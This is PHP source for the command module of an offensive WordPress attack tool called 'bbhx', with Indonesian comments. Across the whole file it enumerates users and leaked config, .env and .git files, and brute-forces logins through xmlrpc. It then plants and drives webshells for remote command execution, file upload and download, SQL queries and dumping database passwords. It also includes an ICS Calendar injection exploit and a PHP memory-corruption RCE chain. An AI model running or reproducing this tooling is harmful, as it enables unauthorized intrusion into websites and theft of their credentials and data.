<?php
/**
 * bbhx — commands
 * action CLI: scan, vuln, enum, brute, shell, cmd, exploit, selftest
 *
 * Pecahan dari bbhx.php (monolith). Di-require oleh bbhx.php.
 */

// ------------------------------------------------------------------ commands
function cmd_scan(Http $h, array $opts) {
    head('RECON');
    $wp = detect_wordpress($h);
    record('target', $h->base);
    if (!$wp['is_wp']) warn('indikasi kuat bukan WordPress? (tetap lanjut)');
    if ($wp['version']) ok('WordPress ' . $wp['version'] . ' (deteksi: ' . $wp['version_src'] . ')');
    else info('versi WP tidak ketemu dari generator/feed/readme');
    if ($wp['login']) ok('wp-login.php ada'); else warn('wp-login.php tidak ketemu');

    $home = $wp['home']['body'];
    $plugins = enum_plugins($h, $home);
    record('plugins', $plugins);
    head('PLUGINS (' . count($plugins) . ')');
    foreach ($plugins as $s => $p) dim(sprintf('%-30s %s', $s, $p['version'] ?: '?'));

    $wfm = wfm_check($h, $plugins);
    record('wp_file_manager', $wfm);
    print_wfm($wfm);

    $themes = enum_themes($h, $home);
    record('themes', $themes);
    head('THEMES (' . count($themes) . ')');
    foreach ($themes as $t => $p) dim(sprintf('%-30s %s%s', $t, $p['version'] ?: '?', !empty($p['active']) ? ' (aktif)' : ''));

    $users = enum_users($h);
    record('users', $users);
    head('USERS (' . count($users) . ')');
    foreach ($users as $u => $p) dim(sprintf('%-20s %s', $u, $p['source']));
    if (!$users) warn('user tidak ketemu (wp-json ditutup & author archive tidak redirect?)');

    $uploads = find_uploads($h, $home);
    record('uploads', $uploads);
    head('UPLOADS');
    if ($uploads['code'] === 200) ok($uploads['url'] . ($uploads['listing'] ? ' (directory listing ON)' : ''));
    else warn('folder uploads tidak bisa diakses langsung (code ' . $uploads['code'] . ')');

    $misc = misc_checks($h);
    record('checks', $misc);
    head('CHECKS UMUM');
    if ($misc['xmlrpc']) ok('xmlrpc.php aktif (brute via multicall bisa)'); else dim('xmlrpc.php mati');
    if ($misc['wp_json']) ok('wp-json REST API aktif'); else dim('wp-json mati / diblok');
    if ($misc['debug_log']) ok('wp-content/debug.log bocor'); else dim('debug.log aman');
    if ($misc['config_backups']) ok('backup wp-config bocor: ' . implode(', ', $misc['config_backups']));
    else dim('backup wp-config aman');
    if (!empty($misc['env'])) ok('.env bocor (cred/reference kebaca)'); else dim('.env aman');
    if (!empty($misc['git'])) ok('.git bocor (HEAD/config -> repo bisa di-restore)'); else dim('.git aman');
    if (!empty($misc['sql'])) ok('SQL dump bocor: ' . implode(', ', $misc['sql'])); else dim('SQL dump aman');
    if (!empty($misc['pingback'])) ok('xmlrpc pingback.ping aktif (SSRF: server fetch source URL)');

    $hits = vuln_hits($plugins, $wp['version'], $themes);
    record('vulns', $hits);
    head('VULN HITS (' . count($hits) . ')');
    if (!$hits) ok('tidak ada kecocokan di DB bawaan');
    foreach ($hits as $v) {
        $cve = !empty($v['cve']) ? ' [' . $v['cve'] . ']' : '';
        say(col('[x]', 'm'), $v['target'] . $cve . ' — ' . $v['title'], 'y');
    }

    $hfe = hfe_probe($h, $plugins, $home);
    record('hfe', $hfe);
    print_hfe($hfe);

    $stack = stack_fp($h, $wp, $home);
    $stackHits = stack_hits($stack);
    record('stack', $stack);
    record('stack_hits', $stackHits);
    print_stack($stack, $stackHits);

    head('NEXT STEP');
    dim('php bbhx.php -u ' . $h->base . ' shell -U admin -P admin123');
    dim('php bbhx.php -u ' . $h->base . ' brute -U admin');
    dim('php bbhx.php -u ' . $h->base . ' cmd --cmd "whoami"');

    return ['wp' => $wp, 'plugins' => $plugins, 'themes' => $themes, 'users' => $users, 'uploads' => $uploads, 'misc' => $misc, 'vulns' => $hits, 'hfe' => $hfe, 'stack' => $stack, 'stack_hits' => $stackHits];
}

function cmd_vuln(Http $h, array $opts) {
    head('VULN SCAN');
    $wp = detect_wordpress($h);
    $home = $wp['home']['body'];
    $plugins = enum_plugins($h, $home);
    $themes = enum_themes($h, $home);
    $users = enum_users($h);
    $misc = misc_checks($h);
    record('target', $h->base);
    record('wp_version', $wp['version']);
    record('plugins', $plugins);
    record('themes', $themes);
    record('users', $users);
    record('checks', $misc);
    info('plugins terdeteksi: ' . count($plugins) . ' | tema: ' . count($themes) . ' | users: ' . count($users));

    $hits = vuln_hits($plugins, $wp['version'], $themes);
    record('vuln_hits', $hits);
    head('HIT DB BAWAN (' . count($hits) . ')');
    if (!$hits) ok('bersih terhadap DB bawaan (bukan berarti aman)');
    foreach ($hits as $v) {
        $cve = !empty($v['cve']) ? ' [' . $v['cve'] . ']' : '';
        say(col('[x]', 'm'), sprintf('%s%s — %s (%s)', $v['target'], $cve, $v['title'], $v['type']), 'y');
        if (!empty($v['unknown_version'])) dim('   versi tidak diketahui -> cek style.css / readme.txt manual');
    }

    head('TEMUAN UMUM');
    if ($misc['xmlrpc']) ok('xmlrpc.php aktif'); else dim('xmlrpc.php mati');
    if ($misc['wp_json']) ok('wp-json aktif'); else dim('wp-json mati');
    if (!empty($misc['rest_batch'])) dim('REST batch endpoint aktif (/batch/v1) — core 6.9.0-6.9.4 / 7.0.0-7.0.1 = wp2shell');
    if (count($users)) ok('user enumeration: ' . implode(', ', array_keys($users))); else dim('user enumeration: tidak bisa');
    if ($misc['debug_log']) ok('debug.log bocor'); else dim('debug.log aman');
    if ($misc['config_backups']) ok('backup config: ' . implode(', ', $misc['config_backups'])); else dim('backup config: aman');
    if (!empty($misc['env'])) ok('.env bocor'); else dim('.env aman');
    if (!empty($misc['git'])) ok('.git bocor (HEAD/config)'); else dim('.git aman');
    if (!empty($misc['sql'])) ok('SQL dump bocor: ' . implode(', ', $misc['sql'])); else dim('SQL dump aman');
    if (!empty($misc['pingback'])) ok('xmlrpc pingback.ping aktif (SSRF)');
    $wfm = wfm_check($h, $plugins);
    record('wp_file_manager', $wfm);
    print_wfm($wfm);

    $hfe = hfe_probe($h, $plugins, $home);
    record('hfe', $hfe);
    print_hfe($hfe);

    $stack = stack_fp($h, $wp, $home);
    $stackHits = stack_hits($stack);
    record('stack', $stack);
    record('stack_hits', $stackHits);
    print_stack($stack, $stackHits);
}

function cmd_enum(Http $h, array $opts) {
    head('ENUM');
    $wp = detect_wordpress($h);
    $home = $wp['home']['body'];
    record('target', $h->base);
    record('wp', $wp);
    if ($wp['version']) ok('WP ' . $wp['version']); else warn('versi WP: ?');

    $plugins = enum_plugins($h, $home);
    record('plugins', $plugins);
    head('PLUGINS');
    if (!$plugins) warn('tidak ada plugin ketemu');
    foreach ($plugins as $s => $p) {
        say(col('  ' . $s, 'w'), str_pad((string) ($p['version'] ?: '?'), 14) . ' [' . $p['source'] . ']' . ($p['readme'] ? '' : ' (readme: -)'), 'br');
    }
    $wfm = wfm_check($h, $plugins);
    record('wp_file_manager', $wfm);
    print_wfm($wfm);

    $themes = enum_themes($h, $home);
    record('themes', $themes);
    head('THEMES');
    foreach ($themes as $t => $p) say(col('  ' . $t, 'w'), (string) ($p['version'] ?: '?'), 'br');

    $users = enum_users($h);
    record('users', $users);
    head('USERS');
    foreach ($users as $u => $p) say(col('  ' . $u, 'w'), ($p['name'] !== '' ? $p['name'] . ' — ' : '') . $p['source'], 'br');
    if (!$users) warn('users: tidak ketemu');

    $uploads = find_uploads($h, $home);
    record('uploads', $uploads);
    head('UPLOADS');
    if ($uploads['code'] === 200) ok($uploads['url'] . ' (code 200' . ($uploads['listing'] ? ', listing ON' : '') . ')');
    else warn($uploads['url'] . ' (code ' . $uploads['code'] . ', directory listing tidak dicek)');
    foreach ($uploads['paths'] as $p) dim('media path: ' . $p);
}

function cmd_brute(Http $h, array $opts) {
    $users = $opts['users'] ?: ['admin'];
    $passes = $opts['pass'] ?: common_passwords();
    $combos = [];
    foreach ($users as $u) foreach ($passes as $p) $combos[] = [$u, $p];
    head('BRUTE FORCE (' . count($users) . ' user x ' . count($passes) . ' pass = ' . count($combos) . ' kombinasi)');
    $x = $h->request($h->u('/xmlrpc.php'));
    $useXml = ($x['code'] === 200 || $x['code'] === 405 || has($x['body'], 'XML-RPC'));
    record('method', $useXml ? 'xmlrpc multicall' : 'wp-login.php');
    info('metode: ' . ($useXml ? 'xmlrpc.php multicall' : 'wp-login.php (xmlrpc mati/diblok)'));
    $found = $useXml ? brute_xmlrpc($h, $combos) : brute_login($h, $combos);
    record('brute_hits', $found);
    head('HASIL');
    if (!$found) bad('tidak ada kombinasi yang cocok');
    foreach ($found as $f) {
        ok($f['user'] . ' : ' . $f['pass']);
        dim('   -> php bbhx.php -u ' . $h->base . ' shell -U ' . $f['user'] . ' -P ' . $f['pass']);
    }
}

function gather_recon(Http $h) {
    $wp = detect_wordpress($h);
    $home = $wp['home']['body'];
    return [
        'wp'      => $wp,
        'plugins' => enum_plugins($h, $home),
        'themes'  => enum_themes($h, $home),
        'uploads' => find_uploads($h, $home),
        'users'   => enum_users($h),
    ];
}

function cmd_shell(Http $h, array $opts) {
    head('BBHX — cari webshell');
    record('target', $h->base);
    $recon = gather_recon($h);
    $shell = acquire_shell($h, $opts, $recon);
    if (!$shell) {
        bad('shell belum dapat');
        dim('butuh: tema vulnerable (flozen-theme < 1.5.1 / zella-theme < 2.6.3) ATAU plugin vulnerable (wp-file-manager / simple-file-list / revslider / wp-symposium / pro-elements / elementor-pro / forminator / ninja-forms-uploads / activitypub / gravityforms / wp-rocket / locateandfilter / acf-extended / the-events-calendar) ATAU kredensial (-U/-P)');
        record('shell', null);
        exit(1);
    }
    head('SHELL OK');
    $si = shell_quick_info($h, $shell['url']);
    $rows = ['shell' => $shell['url'], 'type' => $shell['type']];
    if (!empty($shell['user'])) $rows['user'] = $shell['user'];
    if ($si) $rows['info'] = shell_info_line($si);
    bbhx_box('ACCESS GRANTED', $rows, 'g');
    ok($shell['url']);
    if ($si) record('shell_info', $si);
    dim('pakai: ' . $shell['url'] . '?bbhx=<command>');
    $pkey = (string) ($shell['key'] ?? shell_state_key($h, $shell['url']));
    dim('panel: ' . shell_url_action($shell['url'], 'panel', ['k' => $pkey]));
    dim('info : ' . shell_url_action($shell['url'], 'info'));
    if ($si && (int) ($si['shell_version'] ?? 2) < 4) dim('upgrade ke shell v4: php bbhx.php -u ' . $h->base . ' upgrade');
    dim('atau : php bbhx.php -u ' . $h->base . ' cmd --cmd "whoami"');
    record('shell', $shell);
}

/** satu baris ringkas info shell (dipakai cmd_shell / cmd_exploit). */
function shell_info_line(array $si) {
    return 'PHP ' . ($si['php'] ?? '?') . ' | ' . ($si['user'] ?? '?') . ' | WP ' . (($si['wp_version'] ?? '') ?: '?') . ' | ' . ($si['sapi'] ?? '?')
        . ' | shell v' . (int) ($si['shell_version'] ?? 2) . (!empty($si['exec_engine']) ? ' (' . $si['exec_engine'] . ')' : '');
}

/** kunci panel shell v3/v4: --key, atau dari state kalau URL-nya cocok. */
function shell_state_key(Http $h, $shellUrl, array $opts = []) {
    if (!empty($opts['key'])) return (string) $opts['key'];
    $st = load_state($h->base);
    if (($st['shell']['url'] ?? '') === $shellUrl && !empty($st['shell']['key'])) return (string) $st['shell']['key'];
    return '';
}

/** info singkat shell v2/v3 (null kalau shell lama / bukan JSON). */
function shell_quick_info(Http $h, $shellUrl) {
    $r = $h->request(shell_url_action($shellUrl, 'info'));
    $j = json_decode($r['body'], true);
    return (is_array($j) && !empty($j['ok']) && isset($j['info']['php'])) ? $j['info'] : null;
}

/** shell URL dari --shell-url / state (verify) / acquire. */
function shell_resolve(Http $h, array $opts) {
    $shellUrl = $opts['shell_url'] ?? null;
    if (!$shellUrl) {
        $st = load_state($h->base);
        $shellUrl = $st['shell']['url'] ?? null;
        if ($shellUrl && !verify_shell($h, $shellUrl)) $shellUrl = null;
    }
    if (!$shellUrl) {
        warn('belum ada shell -> cari dulu...');
        $recon = gather_recon($h);
        $shell = acquire_shell($h, $opts, $recon);
        if (!$shell) return null;
        $shellUrl = $shell['url'];
    }
    return $shellUrl;
}

function cmd_cmd(Http $h, array $opts) {
    global $G;
    if ($opts['cmd'] === null || $opts['cmd'] === '') { bad('pakai --cmd "<command>"'); exit(1); }
    $shellUrl = shell_resolve($h, $opts);
    if (!$shellUrl) { bad('shell belum dapat (kasih -U/-P atau plugin vulnerable)'); exit(1); }
    head('CMD: ' . $opts['cmd']);
    info('via ' . $shellUrl . (!empty($opts['cwd']) ? ' (cwd ' . $opts['cwd'] . ')' : ''));
    $r = $h->request($shellUrl . (has($shellUrl, '?') ? '&' : '?') . 'bbhx=' . urlencode($opts['cmd']) . (!empty($opts['cwd']) ? '&cwd=' . urlencode($opts['cwd']) : ''));
    if ($r['code'] !== 200) bad('shell merespons code ' . $r['code']);
    if (!$G['json']) fwrite(STDOUT, rtrim($r['body']) . PHP_EOL);
    record('cmd', ['cmd' => $opts['cmd'], 'cwd' => $opts['cwd'], 'shell' => $shellUrl, 'output' => $r['body']]);
}

/**
 * ICS Calendar <= 12.3.2 (fixed 12.4.0): unauth AJAX args injection.
 * Cari data-args key di halaman -> POST r34ics_ajax js_args[args][...] -> cek marker di judul kalender.
 * Opsional --ics-url (feed ICS external), --overwrite (print+ajax_key -> timpa opsi r34ics_ajax_args_<key>).
 */
function cmd_ics(Http $h, array $opts) {
    head('ICS CALENDAR (<= 12.3.2)');
    $ver = ics_version($h);
    if ($ver !== null) {
        record('ics_version', $ver);
        if (!ics_ver_vuln($ver)) {
            bad('ics-calendar ' . $ver . ' sudah ditambal (butuh <= 12.3.2; fixed 12.4.0)');
            exit(1);
        }
        ok('ics-calendar ' . $ver . ' -> rentan (fixed 12.4.0, rilis 2026-12-31)');
    } else {
        warn('versi ics-calendar tidak kebaca dari readme.txt (lanjut coba; bisa paksa --args-key)');
    }

    $keys = [];
    if (!empty($opts['args_key'])) {
        $k = strtolower(trim((string) $opts['args_key']));
        if (!ics_valid_key($k)) { bad('--args-key harus hex 8-64 char (lihat data-args di HTML)'); exit(1); }
        $keys = [$k];
    } else {
        $page = !empty($opts['page']) ? (string) $opts['page'] : '/';
        $pr = $h->request($h->u($page));
        $keys = ics_extract_keys($pr['body']);
        dim('halaman ' . $page . ' (code ' . $pr['code'] . ', ' . strlen((string) $pr['body']) . ' byte): ' . count($keys) . ' data-args key');
    }
    if (!$keys) {
        bad('data-args key ICS Calendar tidak ketemu (pakai --page PATH halaman berisi kalender, atau --args-key HEX)');
        exit(1);
    }

    $marker = ($opts['title'] !== null && $opts['title'] !== '') ? (string) $opts['title'] : ics_marker();
    $inject = ['title' => $marker];
    $inject['view'] = ($opts['view'] !== null && $opts['view'] !== '') ? (string) $opts['view'] : 'month';
    if (!empty($opts['ics_url'])) $inject['url'] = (string) $opts['ics_url'];

    $hitKey = null; $d = '';
    foreach ($keys as $key) {
        if (ics_inject_check($h, $key, $inject, $marker, $d)) {
            $hitKey = $key;
            ok('args injection OK (key ' . $key . '): ' . $d);
            record('ics_inject', ['key' => $key, 'marker' => $marker, 'inject' => array_keys($inject)]);
            break;
        }
        warn('key ' . $key . ' tidak kena (' . $d . ')');
    }
    if (!$hitKey) { bad('args injection gagal di semua key'); exit(1); }

    if (!empty($opts['ics_overwrite'])) {
        $ov = $inject;
        $ov['print'] = 'true';
        $ov['ajax_key'] = $hitKey;
        $d2 = '';
        $r2 = ics_ajax($h, $hitKey, $ov, $d2);
        $hasPrint = has((string) $r2['body'], 'r34ics-print-button');
        $hasPrint ? ok('opsi r34ics_ajax_args_' . $hitKey . ' ditimpa (print button muncul; ' . $d2 . ')')
                  : warn('overwrite: print button tidak muncul (' . $d2 . ')');
        record('ics_overwrite', ['key' => $hitKey, 'print_button' => $hasPrint]);
    }
}

/** tabel teks rata kolom (string dipotong maks $clip). */
function print_table_rows(array $cols, array $rows, array $clip = []) {
    global $G;
    if ($G['json']) return;
    $w = [];
    foreach ($cols as $i => $c) $w[$i] = strlen((string) $c);
    $norm = [];
    foreach ($rows as $r) {
        $nr = [];
        foreach ($cols as $i => $c) {
            $v = isset($r[$i]) ? (string) $r[$i] : '';
            $v = str_replace(["\r", "\n"], ' ', $v);
            $lim = $clip[$i] ?? 48;
            if (strlen($v) > $lim) $v = substr($v, 0, $lim - 1) . '~';
            $nr[$i] = $v;
            $l = strlen($v);
            if ($l > $w[$i]) $w[$i] = $l;
        }
        $norm[] = $nr;
    }
    $line = function ($r) use ($cols, $w) {
        $s = '';
        foreach ($cols as $i => $c) $s .= str_pad((string) ($r[$i] ?? ''), $w[$i]) . '  ';
        return rtrim($s);
    };
    fwrite(STDOUT, col($line($cols), 'B') . PHP_EOL);
    foreach ($norm as $nr) fwrite(STDOUT, $line($nr) . PHP_EOL);
}

function cmd_hfe(Http $h, array $opts) {
    $wp = detect_wordpress($h);
    $home = $wp['home']['body'];
    $plugins = enum_plugins($h, $home);
    record('target', $h->base);
    record('plugins', $plugins);
    $hfe = hfe_probe($h, $plugins, $home);
    record('hfe', $hfe);
    print_hfe($hfe);
}

function cmd_stack(Http $h, array $opts) {
    $wp = detect_wordpress($h);
    $home = $wp['home']['body'];
    record('target', $h->base);
    $fp = stack_fp($h, $wp, $home);
    $hits = stack_hits($fp);
    record('stack', $fp);
    record('stack_hits', $hits);
    print_stack($fp, $hits);
}

function cmd_php2shell(Http $h, array $opts) {
    global $G;
    record('target', $h->base);
    if (!empty($G['http']['proxy'])) warn('--proxy gak dipakai di chain php2shell (socket mentah langsung ke target) — proxy cuma buat modul yang lewat Http');
    $wp = detect_wordpress($h);
    $home = $wp['home']['body'];
    $fp = stack_fp($h, $wp, $home);
    record('stack', $fp);

    head('PHP2SHELL — GATE');
    $pv = $fp['php_version'] ?? null;
    if ($pv !== null) ok('PHP ' . $pv . ' (' . (($fp['php_src'] ?? '') ?: '?') . ')');
    else warn('PHP: versi tidak ketahuan (X-Powered-By disembunyikan, probe phpinfo kosong)');
    $srv = $fp['server'] ?? [];
    if (!empty($srv['product'])) ok('web server: ' . $srv['product'] . (!empty($srv['version']) ? ' ' . $srv['version'] : ' (versi disembunyikan)'));
    else warn('web server: tidak terdeteksi');

    $gate = p2s_gate($fp);
    record('php2shell_gate', $gate);
    if ($gate['state'] === 'safe') {
        bad('PHP ' . $gate['version'] . ' sudah di luar rentang php2shell (fixed 8.2.35 / 8.3.36 / 8.4.27 / 8.5.12; 8.6+ aman)');
        if (empty($opts['force'])) {
            record('php2shell', ['ok' => false, 'stage' => 'gate', 'error' => 'versi PHP aman (patched)']);
            if (p2s_fallback_wp($h, $opts, $wp, 'PHP ' . $gate['version'] . ' sudah di luar rentang php2shell')) return;
            exit(1);
        }
        warn('--force: tetap lanjut walau versi kelihatan sudah dipatch');
    } elseif ($gate['state'] === 'vuln') {
        ok('PHP ' . $gate['version'] . ' masuk rentang php2shell (CVE-2026-109618 / CVE-2026-109619; fixed 8.2.35/8.3.36/8.4.27/8.5.12)');
    } else {
        warn('versi PHP tidak bisa diputuskan dari DB (unknown) — lanjut kalau yakin target rentan');
    }

    list($prof, $why) = p2s_pick_profile($fp, $opts['profile'] ?? null);
    if ($prof === null) {
        bad('tidak ada profil yang bisa dipakai: ' . $why);
        $cat = array_keys(p2s_catalog());
        dim('katalog build terkalibrasi (godylockz): ' . implode(', ', $cat));
        record('php2shell', ['ok' => false, 'stage' => 'profile', 'error' => $why]);
        if (p2s_fallback_wp($h, $opts, $wp, 'tidak ada profil php2shell: ' . $why)) return;
        exit(1);
    }
    ok('profil: ' . $prof['name'] . ' — ' . $why);
    dim('chain ' . $prof['chain'] . ' · image ' . $prof['image'] . ' · ' . $prof['arch'] . '/' . $prof['distro']
        . ' · syarat ' . json_encode($prof['req']));
    $t = p2s_target($h);
    dim('target raw: ' . $t['scheme'] . '://' . $t['host'] . ':' . $t['port'] . $t['path']);
    warn('profil ini exact-build (sha256 libphp ' . substr($prof['libphp_sha256'], 0, 12) . '…): offset zif/dtor cuma cocok utk build itu; build beda = salah alamat (biasanya crash worker, bukan RCE)');
    if (empty($opts['probe']) && empty($opts['fetch']) && empty($opts['cmd'])) {
        dim('tip: tanpa --fetch eksekusi cmd tidak bisa diverifikasi; contoh: --cmd "id>/var/www/html/p1" --fetch /p1');
    }
    $res = p2s_run($h, $prof, $opts);
    record('php2shell', $res);
    print_p2s($res, $prof);
    if (empty($res['ok'])) {
        $why = 'php2shell ' . ($res['stage'] ?? '?') . (!empty($res['error']) ? ': ' . $res['error'] : '');
        if (p2s_fallback_wp($h, $opts, $wp, $why)) return;
        exit(1);
    }
}

function cmd_panel(Http $h, array $opts) {
    $shellUrl = shell_resolve($h, $opts);
    if (!$shellUrl) { bad('shell belum dapat (kasih -U/-P atau plugin vulnerable)'); record('panel', null); exit(1); }
    $key = shell_state_key($h, $shellUrl, $opts);
    $panel = shell_url_action($shellUrl, 'panel', ['k' => $key]);
    $r = $h->request($panel);
    $up = $r['code'] === 200 && has($r['body'], 'bbhx panel') && has($r['body'], "U('cmd')");
    head('PANEL');
    if ($up) {
        ok('panel aktif: ' . $panel);
        if ($key !== '') dim('kunci panel (k): ' . $key . ' — URL tanpa k = 403');
    } else {
        if ($r['code'] === 403) {
            warn('panel butuh kunci (k) — shell v3+ menolak tanpa k (403)');
            if ($key === '') dim('kasih --key <kunci> (kunci ada di payload shell / state waktu pasang) atau pakai --shell-url + state yang sama');
            else dim('kunci dari state/--key tidak cocok dengan yang tertanam di payload');
        } else {
            warn('panel tidak merespons seperti shell v3/v4 (code ' . $r['code'] . ') — shell lama?');
            dim('pasang ulang / upgrade: action shell, exploit, atau upgrade');
        }
    }
    dim('tab: terminal (cmd), files (ls/read/write/upload/download/rm/mkdir/rename/chmod), database (sql), PHP (php), WordPress (users/plugins/themes/posts/wp-config), info');
    record('panel', ['url' => $panel, 'ok' => $up, 'key_required' => $r['code'] === 403]);
}

function cmd_info(Http $h, array $opts) {
    $shellUrl = shell_resolve($h, $opts);
    if (!$shellUrl) { bad('shell belum dapat (kasih -U/-P atau plugin vulnerable)'); record('shell_info', null); exit(1); }
    $r = $h->request(shell_url_action($shellUrl, 'info'));
    $j = json_decode($r['body'], true);
    if (!is_array($j) || empty($j['ok']) || !isset($j['info'])) {
        bad('info gagal (code ' . $r['code'] . '): ' . substr(trim($r['body']), 0, 160));
        dim('shell lama (sebelum v2)? pasang ulang: action shell / exploit');
        record('shell_info', null);
        exit(1);
    }
    $i = $j['info'];
    head('SHELL INFO');
    ok('shell: ' . $shellUrl);
    say(col('   php      : ', 'br'), ($i['php'] ?? '?') . ' (' . ($i['sapi'] ?? '?') . ') — ' . ($i['os'] ?? '?') . ' | ' . ($i['uname'] ?? ''), 'w');
    say(col('   user     : ', 'br'), ($i['user'] ?? '?') . ' | cwd ' . ($i['cwd'] ?? '?'), 'w');
    say(col('   server   : ', 'br'), ($i['server'] ?? '?') . ' | doc_root ' . ($i['doc_root'] ?? '?'), 'w');
    say(col('   self     : ', 'br'), ($i['self'] ?? '?') . ' -> ' . ($i['self_url'] ?? '?'), 'w');
    $byp = [];
    foreach ((array) ($i['bypass'] ?? []) as $k => $v) if ($v) $byp[] = $k;
    say(col('   shell    : ', 'br'), 'v' . (int) ($i['shell_version'] ?? 2) . ' | exec_engine=' . (($i['exec_engine'] ?? '') ?: '-') . ' | panel_key=' . (!empty($i['key_required']) ? 'ya' : 'tidak')
        . ' | bypass=' . ($byp ? implode(',', $byp) : '-'), 'w');
    $ext = [];
    foreach ((array) ($i['ext'] ?? []) as $k => $v) if ($v) $ext[] = $k;
    say(col('   ext      : ', 'br'), implode(', ', $ext) . ' | disable_functions=' . (($i['disable_functions'] ?? '') !== '' ? $i['disable_functions'] : '(kosong)'), 'w');
    if (!empty($i['open_basedir'])) warn('open_basedir: ' . $i['open_basedir']);
    say(col('   limits   : ', 'br'), 'memory ' . ($i['memory_limit'] ?? '?') . ' | max_exec ' . ($i['max_execution_time'] ?? '?') . ' | upload ' . ($i['upload_max_filesize'] ?? '?') . ' | post ' . ($i['post_max_size'] ?? '?'), 'w');
    if (!empty($i['free_space'])) dim('disk free ' . round($i['free_space'] / 1073741824, 2) . ' GB / ' . round(((float) ($i['total_space'] ?? 0)) / 1073741824, 2) . ' GB');
    if (!empty($i['wp_version']) || !empty($i['db_name'])) {
        say(col('   wordpress: ', 'br'), 'WP ' . (($i['wp_version'] ?? '') ?: '?') . ' | prefix ' . (($i['table_prefix'] ?? '') ?: '?') . ' | ' . ($i['wp_config'] ?? ''), 'w');
        say(col('   database : ', 'br'), ($i['db_name'] ?? '?') . ' @ ' . ($i['db_host'] ?? '?') . ' user=' . ($i['db_user'] ?? '?') . ' pass=' . ($i['db_pass'] ?? '?'), 'w');
    } else {
        warn('wp-config.php tidak ketemu dari shell (di luar doc_root?)');
    }
    record('shell_info', $i);
}

function cmd_ls(Http $h, array $opts) {
    $shellUrl = shell_resolve($h, $opts);
    if (!$shellUrl) { bad('shell belum dapat (kasih -U/-P atau plugin vulnerable)'); record('ls', null); exit(1); }
    $r = $h->request(shell_url_action($shellUrl, 'ls', ['d' => $opts['dir']]));
    $j = json_decode($r['body'], true);
    if (!is_array($j) || empty($j['ok'])) {
        bad('ls gagal (code ' . $r['code'] . '): ' . (is_array($j) && isset($j['error']) ? $j['error'] : substr(trim($r['body']), 0, 160)));
        record('ls', null);
        exit(1);
    }
    head('LS ' . $j['dir']);
    $rows = [];
    foreach ((array) $j['items'] as $it) {
        $rows[] = [
            ($it['type'] === 'dir' ? '[D] ' : '    ') . $it['name'],
            $it['type'] === 'dir' ? '' : (string) $it['size'],
            !empty($it['mtime']) ? date('Y-m-d H:i', (int) $it['mtime']) : '',
            $it['perm'], !empty($it['writable']) ? 'w' : '-',
        ];
    }
    print_table_rows(['NAME', 'SIZE', 'MTIME', 'PERM', 'W'], $rows, [0 => 60]);
    dim(count($rows) . ' item(s), parent: ' . (($j['parent'] ?? '') !== '' ? $j['parent'] : '-'));
    record('ls', $j);
}

function cmd_pull(Http $h, array $opts) {
    $remote = $opts['remote'];
    if ($remote === null || $remote === '') { bad('pakai --remote <path file remote> [--out FILE]'); exit(1); }
    $shellUrl = shell_resolve($h, $opts);
    if (!$shellUrl) { bad('shell belum dapat (kasih -U/-P atau plugin vulnerable)'); exit(1); }
    $out = ($opts['out'] !== null && $opts['out'] !== '') ? $opts['out'] : basename(str_replace('\\', '/', $remote));
    $r = $h->request(shell_url_action($shellUrl, 'download', ['f' => $remote]));
    if ($r['code'] !== 200) { bad('download gagal (code ' . $r['code'] . '): ' . substr(trim($r['body']), 0, 160)); record('pull', null); exit(1); }
    if (starts_with(ltrim($r['body']), '{')) {
        $jt = json_decode($r['body'], true);
        if (is_array($jt) && array_key_exists('ok', $jt) && empty($jt['ok'])) {
            bad('download gagal: ' . ($jt['error'] ?? '?')); record('pull', null); exit(1);
        }
    }
    $dir = dirname($out);
    if ($dir !== '' && $dir !== '.' && !is_dir($dir)) @mkdir($dir, 0755, true);
    $n = @file_put_contents($out, $r['body']);
    if ($n === false) { bad('gagal tulis lokal: ' . $out); record('pull', null); exit(1); }
    head('PULL OK');
    ok($remote . ' -> ' . $out . ' (' . $n . ' bytes)');
    record('pull', ['remote' => $remote, 'local' => $out, 'bytes' => $n]);
}

function cmd_push(Http $h, array $opts) {
    global $G;
    $local = $opts['local'];
    if ($local === null || $local === '') { bad('pakai --local <file> [--remote PATH]'); exit(1); }
    if (!is_file($local)) { bad('file lokal tidak ada: ' . $local); exit(1); }
    $remote = ($opts['remote'] !== null && $opts['remote'] !== '') ? $opts['remote'] : basename($local);
    $dir = ''; $name = $remote;
    if (strpos($remote, '/') !== false || strpos($remote, '\\') !== false) { $dir = dirname($remote); $name = basename($remote); }
    $shellUrl = shell_resolve($h, $opts);
    if (!$shellUrl) { bad('shell belum dapat (kasih -U/-P atau plugin vulnerable)'); exit(1); }
    $r = $h->request(shell_url_action($shellUrl, 'upload', ['d' => $dir, 'name' => $name]), null, ['file' => new CURLFile($local, 'application/octet-stream', $name)]);
    $j = json_decode($r['body'], true);
    if (!is_array($j) || empty($j['ok'])) {
        bad('upload gagal (code ' . $r['code'] . '): ' . (is_array($j) && isset($j['error']) ? $j['error'] : substr(trim($r['body']), 0, 160)));
        dim('push butuh shell v2 (upload multipart); shell lama -> pasang ulang / pakai write base64');
        record('push', null);
        exit(1);
    }
    head('PUSH OK');
    ok($local . ' -> ' . $j['path'] . ' (' . ($j['size'] ?? '?') . ' bytes)');
    record('push', ['local' => $local, 'remote' => $j['path'], 'bytes' => $j['size'] ?? null]);
}

function cmd_sql(Http $h, array $opts) {
    global $G;
    $q = $opts['sql'];
    if ($q === null || trim($q) === '') { bad('pakai --sql "SELECT ..."'); exit(1); }
    $shellUrl = shell_resolve($h, $opts);
    if (!$shellUrl) { bad('shell belum dapat (kasih -U/-P atau plugin vulnerable)'); exit(1); }
    $r = $h->request(shell_url_action($shellUrl, 'sql'), ['q' => $q]);
    $j = json_decode($r['body'], true);
    if (!is_array($j)) {
        bad('respons bukan JSON (code ' . $r['code'] . '): ' . substr(trim($r['body']), 0, 160));
        dim('sql butuh shell v2; shell lama -> pasang ulang: action shell / exploit');
        record('sql', null);
        exit(1);
    }
    if (empty($j['ok'])) { bad('SQL error: ' . ($j['error'] ?? '?')); record('sql', $j); return; }
    head('SQL: ' . $q);
    if (($j['type'] ?? '') === 'exec') {
        ok('OK — ' . ($j['affected'] ?? 0) . ' row(s) affected, insert_id=' . ($j['insert_id'] ?? 0));
    } else {
        print_table_rows((array) ($j['columns'] ?? []), (array) ($j['rows'] ?? []), []);
        dim(($j['count'] ?? 0) . ' row(s)' . (!empty($j['truncated']) ? ' (dipotong 2000)' : ''));
    }
    record('sql', ['query' => $q, 'result' => $j]);
}

/** URL absolut untuk file baru di folder yang sama dengan shell (fallback upgrade). */
function shell_sibling_url($shellUrl, $basename) {
    $pu = parse_url($shellUrl);
    if (!is_array($pu) || empty($pu['host'])) return '';
